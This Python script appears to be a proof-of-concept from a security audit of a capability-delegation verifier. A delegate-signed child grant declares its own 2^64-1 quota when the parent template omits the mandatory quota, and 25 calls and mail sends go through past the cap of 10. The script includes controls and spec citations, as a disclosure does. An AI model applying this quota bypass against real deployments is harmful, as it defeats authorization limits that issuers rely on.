#!/usr/bin/env python3
"""
PoC QUOTA-01 (HIGH) - depth-2: the delegate (child signer) chooses its own ceiling for a MANDATORY
profile quota when the parent row template does not carry it; R8.5, `delegate.pools`, the root cap
and the per-row `row` account are all vacuous.

Normative text
  * SPEC-06 §3 item 3 (`SL-GRNT-010`): "Every verifier MUST check BOTH the whole parent allocation
    AND the individual child ... every child quota `<=` the template's row cap" (`GRANT_CHILD_WIDER`).
  * SPEC-06 §2.2 item 1 (`SL-GRNT-007`): every quota is verified against the child's `own` account
    "**and** the parent's per-row `row` account".
  * PROFILE-agent-v1 §6.2: child reservations are "bounded across all sibling rows by R8.5".
  * PROFILE-mail-v1 §4.1: "Every `mail/send` capability MUST carry a matching ... quota (refusing
    `QUOTA_EXCEEDED` if omitted)"; `registry/actions.json` `required_quotas`.
  * SPEC-00 `SL-ARCH-005`: delegated authority "MUST ONLY narrow ... across ... additive quotas,
    whole-parent pool sums".

Verifier (`tools/seallink_verifier.py`)
  * `admit_and_reserve` Step 12 checks `required_quotas` on the matched LEAF capability only
    (l.9105-9116); nothing requires the parent template capability to carry it.
  * `row_max = parent_row_caps.get(pk_t, int(q["max"]))` (l.9161): if the template has no cap for
    the quota key, the row ceiling silently becomes the CHILD's own signed `max`.
  * `_capability_narrows` (l.8676-8678) only iterates the PARENT's quota keys; `sl.check_whole_
    parent_budget_r85` only sums quota keys that appear in templates and never compares a child
    quota with `delegate.pools` / the root cap.

Attacker: the holder of `delegate.key` (malicious delegate or compromised delegation signer - the
very compromise R8.5 / `child_seal_key` separation is designed to bound). Precondition: the issuer's
row template names a quota-consuming action without repeating the mandatory quota (it relies on the
root quota + `delegate.pools`). At depth 1 the same omission fails closed (`QUOTA_EXCEEDED`).

Run from the repo root:
    .temp/venv/bin/python audit-artifacts/spec3-auth/poc_quota_01_template_missing_required_quota_child_unbounded.py
Exit status: 0 iff the vulnerability reproduces (controls behave AND the attack is admitted).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any, Callable

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_refusal_matrix as brm  # noqa: E402  (imported as a module only; nothing is rebuilt)

GEN = brm.GENESIS_MAIN
T = "station:id/station-a:tools"
BIG = "18446744073709551615"  # 2^64 - 1
N_ATTACK = 25  # > root cap (10) and > delegate.pools (10) and > stock row cap (2)


def _iss_digest(env: dict[str, Any]) -> str:
    prep = {
        "genesis": GEN,
        "grant_content_addr": sl.content_addr(env),
        "grant_id": sl.object_id(env["payload"]),
        "type": "seallink-issuance/1",
    }
    return sl.signing_digest(prep).hex()


def build(
    parent_mut: Callable[[dict[str, Any]], None] | None = None,
    child_mut: Callable[[dict[str, Any]], None] | None = None,
    root_only: bool = False,
) -> dict[str, Any]:
    """Stock `_delegation_fx()` (root -> child, agent/tool) with re-signed / re-anchored mutations."""
    f = brm._delegation_fx()
    parent_env, child_env = f["bundle"]["grants"]
    pp = copy.deepcopy(parent_env["payload"])
    cp = copy.deepcopy(child_env["payload"])
    if parent_mut:
        parent_mut(pp)
    parent_env = sl.sign_envelope(pp, [f["_keys"]["alice_gr"]["sk"]])  # root issuer link.grant key
    pid = sl.object_id(pp)
    cp["parent"]["grant_id"] = pid
    if child_mut:
        child_mut(cp)
    child_env = sl.sign_envelope(cp, [f["_del_k"]["sk"]])  # delegate.key (the attacker's key)
    cid = sl.object_id(cp)
    p_itx, c_itx = brm._h32("p-iss-tx"), brm._h32("c-iss-tx")
    f["chain"]["txs"][p_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, _iss_digest(parent_env)).hex()
    f["chain"]["txs"][c_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, _iss_digest(child_env)).hex()
    ip = copy.deepcopy(f["invocation"]["payload"])
    ip["proof_path"] = [{"grant_id": pid, "issuance_txid": p_itx}]
    if not root_only:
        ip["proof_path"].append({"grant_id": cid, "issuance_txid": c_itx})
    f["invocation"] = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
    f["bundle"]["grants"] = [parent_env, child_env]
    return f


def invoke_n(f: dict[str, Any], n: int) -> tuple[list[str], sv.FencedJournal]:
    """n distinct signed invocations (fresh nonce each) against ONE verifier + ONE fenced journal."""
    v = sv.Tier1Verifier(  # exact vectors/RUNNERS.md §2 defaults
        pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, allow_window_only=False,
        enforce_schemas=True, require_jsonschema=True,
    )
    journal = sv.FencedJournal.from_dict(f["journal"])
    out: list[str] = []
    for i in range(n):
        ip = copy.deepcopy(f["invocation"]["payload"])
        ip["nonce"] = brm._h32(f"poc-quota-01-nonce-{i}")
        inv = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
        res = v.verify_invocation(inv, f["bundle"], sv.ChainView(f["chain"]), journal, f["executor_cfg"])
        out.append(res.verdict if res.verdict != "REFUSE" else str(res.refusal_code))
    return out, journal


def count_q(mx: str) -> dict[str, Any]:
    return {"kind": "seallink/count", "max": mx, "resource": T, "unit": "calls", "window": "term"}


# --- mutations ------------------------------------------------------------------------------
def tpl_drops_quota(pp: dict[str, Any]) -> None:
    """Issuer-side precondition: the row template omits the mandatory `seallink/count`/`calls` quota.
    The root keeps its own cap (10) AND keeps `delegate.pools = [count/calls max 10]`."""
    pp["delegate"]["groups"][0]["template"]["capabilities"][0].pop("quotas")


def child_self_declares_big(cp: dict[str, Any]) -> None:
    """The malicious mutation (signed with delegate.key): child fills in the mandatory quota itself."""
    cp["capabilities"][0]["quotas"] = [count_q(BIG)]


def root_cap_drops_quota(pp: dict[str, Any]) -> None:
    pp["capabilities"][0].pop("quotas")
    pp["delegate"]["pools"] = []
    pp["delegate"]["groups"][0]["template"]["capabilities"][0].pop("quotas")


MT = "mailbox:id/alice:work"


def build_mail(tpl_max: str | None, child_max: str | None) -> dict[str, Any]:
    """Variant B: same chain fixture, but the delegated action is `mail/send` on Alice's mailbox
    (PROFILE-mail-v1 §4.1: 'Every `mail/send` capability MUST carry a matching ... quota')."""
    f = brm._delegation_fx()
    f["executor_cfg"]["name"] = "id/mail-host-a"  # base fixture already pins id/mail-host-a for ("mail","work")
    ex = {"key": f["_keys"]["host_rcpt"]["xonly"], "name": "id/mail-host-a"}

    def mq(mx: str) -> dict[str, Any]:
        return {"kind": "seallink/count", "max": mx, "resource": MT, "unit": "messages", "window": "term"}

    where = {"to": {"suffix": "@partner.example"}}
    parent_env, child_env = f["bundle"]["grants"]
    pp = copy.deepcopy(parent_env["payload"])
    cp = copy.deepcopy(child_env["payload"])
    pp["executor"] = ex
    pp["capabilities"] = [{"action": "mail/send", "quotas": [mq("10")], "target": MT}]
    tcap: dict[str, Any] = {"action": "mail/send", "target": MT, "where": where}
    if tpl_max is not None:
        tcap["quotas"] = [mq(tpl_max)]
    pp["delegate"]["groups"][0]["template"]["capabilities"] = [tcap]
    pp["delegate"]["groups"][0]["template"]["executor"] = ex
    pp["delegate"]["pools"] = [mq("10")]
    parent_env = sl.sign_envelope(pp, [f["_keys"]["alice_gr"]["sk"]])
    pid = sl.object_id(pp)
    ccap: dict[str, Any] = {"action": "mail/send", "target": MT, "where": where}
    if child_max is not None:
        ccap["quotas"] = [mq(child_max)]
    cp["parent"]["grant_id"] = pid
    cp["executor"] = ex
    cp["capabilities"] = [ccap]
    child_env = sl.sign_envelope(cp, [f["_del_k"]["sk"]])
    cid = sl.object_id(cp)
    p_itx, c_itx = brm._h32("p-iss-tx"), brm._h32("c-iss-tx")
    f["chain"]["txs"][p_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, _iss_digest(parent_env)).hex()
    f["chain"]["txs"][c_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, _iss_digest(child_env)).hex()
    ip = copy.deepcopy(f["invocation"]["payload"])
    ip.update({
        "action": "mail/send",
        "arguments": {"body_sha256": brm._h32("body"), "size_bytes": "100", "subject": "hi", "to": "bob@partner.example"},
        "executor": ex,
        "proof_path": [{"grant_id": pid, "issuance_txid": p_itx}, {"grant_id": cid, "issuance_txid": c_itx}],
        "target": MT,
    })
    f["invocation"] = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
    f["bundle"]["grants"] = [parent_env, child_env]
    return f


def main() -> int:
    ok = True

    print("== positive control: stock fixture (template row cap = 2, pool = 10, root cap = 10)")
    base, _ = invoke_n(build(), 3)
    print("   3 child invocations ->", base)
    ok &= base == ["ADMIT", "ADMIT", "QUOTA_EXCEEDED"]

    print("== negative control A: template keeps row cap 2, child self-declares max 2^64-1")
    neg_a, _ = invoke_n(build(child_mut=child_self_declares_big), 1)
    print("   ->", neg_a, "(expected GRANT_CHILD_WIDER)")
    ok &= neg_a == ["GRANT_CHILD_WIDER"]

    print("== negative control B: same omission at depth 1 (root capability without the mandatory quota)")
    neg_b, _ = invoke_n(build(parent_mut=root_cap_drops_quota, root_only=True), 1)
    print("   ->", neg_b, "(expected QUOTA_EXCEEDED: mandatory profile quota missing)")
    ok &= neg_b == ["QUOTA_EXCEEDED"]

    print("== negative control C: template without quota, child also without quota")
    neg_c, _ = invoke_n(
        build(parent_mut=tpl_drops_quota, child_mut=lambda cp: cp["capabilities"][0].pop("quotas")), 1
    )
    print("   ->", neg_c, "(expected QUOTA_EXCEEDED)")
    ok &= neg_c == ["QUOTA_EXCEEDED"]

    print(f"== ATTACK: template without the mandatory quota; child (delegate.key) self-declares max = {BIG}")
    f_att = build(parent_mut=tpl_drops_quota, child_mut=child_self_declares_big)
    root_p = f_att["bundle"]["grants"][0]["payload"]
    print("   issuer-signed root cap      :", root_p["capabilities"][0]["quotas"][0]["max"], "calls (term)")
    print("   issuer-signed delegate.pools:", [q["max"] for q in root_p["delegate"]["pools"]], "calls (term)")
    r85_ok, r85_totals = sl.check_whole_parent_budget_r85(root_p["delegate"], parent_capabilities=root_p["capabilities"])
    print("   R8.5 check on the root      :", r85_ok, "totals =", r85_totals, "(vacuous: no template quota to sum)")
    att, journal = invoke_n(f_att, N_ATTACK)
    admitted = att.count("ADMIT")
    print(f"   {N_ATTACK} child invocations -> {admitted} ADMIT, others = {sorted(set(att) - {'ADMIT'})}")
    last_res = journal.entries[-1]["body"].get("reservations", []) if journal.entries else []
    print("   last reservation lines      :", [(ln["account"], ln["amount"]) for ln in last_res])
    for (scope, qkey, bucket), used in sorted(journal.quotas_used.items()):
        print(f"   journal balance {scope.split(':')[0]:>3}:{scope.split(':')[1][:8]}.. {qkey.split('|')[2]}/{bucket} = {used}")
    attack_ok = admitted == N_ATTACK and r85_ok
    ok &= attack_ok

    print("== variant B (`mail/send` from Alice's mailbox; root cap 10 messages, pool 10 messages)")
    mb_base, _ = invoke_n(build_mail("2", "2"), 3)
    mb_wider, _ = invoke_n(build_mail("2", BIG), 1)
    mb_none, _ = invoke_n(build_mail(None, None), 1)
    mb_att, _ = invoke_n(build_mail(None, BIG), N_ATTACK)
    print("   control  template=2  child=2      ->", mb_base)
    print("   control  template=2  child=2^64-1 ->", mb_wider)
    print("   control  template=-  child=-      ->", mb_none)
    print(f"   ATTACK   template=-  child=2^64-1 -> {mb_att.count('ADMIT')}/{N_ATTACK} sends ADMITTED")
    ok &= (
        mb_base == ["ADMIT", "ADMIT", "QUOTA_EXCEEDED"]
        and mb_wider == ["GRANT_CHILD_WIDER"]
        and mb_none == ["QUOTA_EXCEEDED"]
        and mb_att.count("ADMIT") == N_ATTACK
    )

    print()
    print("observed     :", f"{admitted}/{N_ATTACK} child calls ADMITTED on ONE row "
          "(root cap 10, declared pool 10; ceiling taken from the child's own signed quota)")
    print("spec-expected: REFUSE - GRANT_CHILD_WIDER ('every child quota <= the template's row cap', SPEC-06 §3.3)")
    print("               or QUOTA_EXCEEDED (mandatory profile quota absent on the parent row, as at depth 1);")
    print("               in no case more than the issuer-declared pool / root cap of 10.")
    print("RESULT:", "VULNERABLE (reproduced)" if ok else "not reproduced")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
